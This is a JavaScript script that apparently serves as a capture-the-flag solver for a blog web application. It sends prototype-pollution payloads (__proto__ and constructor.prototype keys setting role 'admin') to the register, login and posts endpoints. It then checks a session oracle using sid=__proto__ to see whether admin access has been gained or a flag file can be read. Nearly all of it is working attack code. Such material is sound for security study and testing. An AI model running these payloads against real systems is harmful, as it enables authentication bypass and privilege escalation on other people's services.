import { req } from './cli.mjs';

const B = 'blog-assets-1250000000';
const codeOf = t => (t.match(/<Code>([^<]+)<\/Code>/) || [, t.replace(/\s+/g, ' ').slice(0, 50)])[1];
async function rq(path, opt) {
  for (let i = 0; i < 3; i++) {
    try { return await req(path, opt); } catch { await new Promise(r => setTimeout(r, 100)); }
  }
  return { status: 0, text: '(netfail)', headers: {} };
}
const J = body => ({ method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body) });

// ---- the cleanest possible pollution oracle ----
// If Object.prototype gets polluted, sessions["__proto__"] === Object.prototype becomes a
// truthy "session" whose role/username come from the pollution. /api/me with sid=__proto__
// would then answer 200 instead of 401.
async function oracle(tag) {
  const meProto = await rq('/api/me', { sid: '__proto__' });
  const meCtor = await rq('/api/me', { sid: 'constructor' });
  const cosProto = await rq(`/cos/${B}/flag-part2.txt`, { sid: '__proto__' });
  console.log(`  [${tag}] me(__proto__)=${meProto.status} ${meProto.text.replace(/\s+/g, ' ').slice(0, 60)}` +
    ` | me(constructor)=${meCtor.status} | cos(__proto__)=${cosProto.status} ${codeOf(cosProto.text)}`);
  return meProto.status === 200 || cosProto.status === 200;
}

console.log('=== baseline ===');
await oracle('baseline');

const payloads = [
  ['reg top __proto__', { username: 'pp01', password: 'x', __proto__: { role: 'admin', username: 'admin' } }],
  ['reg top constructor.prototype', { username: 'pp02', password: 'x', constructor: { prototype: { role: 'admin' } } }],
  ['reg nested a.__proto__', { username: 'pp03', password: 'x', a: { __proto__: { role: 'admin' } } }],
  ['reg nested a.constructor.prototype', { username: 'pp04', password: 'x', a: { constructor: { prototype: { role: 'admin' } } } }],
  ['reg role only', { username: 'pp05', password: 'x', role: 'admin' }],
  ['reg __proto__ string', { username: 'pp06', password: 'x', __proto__: 'admin' }],
  ['reg proto via prototype key', { username: 'pp07', password: 'x', prototype: { role: 'admin' } }],
  ['reg __defineGetter__', { username: 'pp08', password: 'x', __defineGetter__: 'role' }],
  ['reg toString obj', { username: 'pp09', password: 'x', toString: { role: 'admin' } }],
  ['reg valueOf obj', { username: 'pp10', password: 'x', valueOf: { role: 'admin' } }],
];

for (const [tag, body] of payloads) {
  const r = await rq('/api/register', J(body));
  console.log(`\n-- ${tag}: register=${r.status} ${r.text.replace(/\s+/g, ' ').slice(0, 70)}`);
  await oracle(tag);
}

console.log('\n=== login-side pollution ===');
for (const [tag, body] of [
  ['login __proto__', { username: 'pp01', password: 'x', __proto__: { role: 'admin' } }],
  ['login constructor.prototype', { username: 'pp01', password: 'x', constructor: { prototype: { role: 'admin' } } }],
]) {
  const r = await rq('/api/login', J(body));
  console.log(`-- ${tag}: login=${r.status} ${r.text.replace(/\s+/g, ' ').slice(0, 70)}`);
  await oracle(tag);
}

console.log('\n=== query-string pollution (authenticated) ===');
const l = await rq('/api/login', J({ username: 'pp01', password: 'x' }));
const sid = (l.headers?.['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];
console.log(' sid =', sid);
const qs = ['page_id[__proto__][role]=admin&page_id=MQ==',
  '__proto__[role]=admin&page_id=MQ==',
  'page_id=MQ==&__proto__[username]=admin&__proto__[role]=admin',
  'constructor[prototype][role]=admin&page_id=MQ==',
  'page_id[constructor][prototype][role]=admin',
  'page_id[]=MQ==', 'page_id[0]=MQ==', 'page_id[a]=MQ==',
  'page_id=MQ==&page_id[__proto__]=x'];
for (const q of qs) {
  const r = await rq('/api/posts?' + q, { sid });
  console.log(` ${String(r.status).padEnd(4)} ?${q.padEnd(56)} ${r.text.replace(/\s+/g, ' ').slice(0, 60)}`);
}
await oracle('after qs pollution');
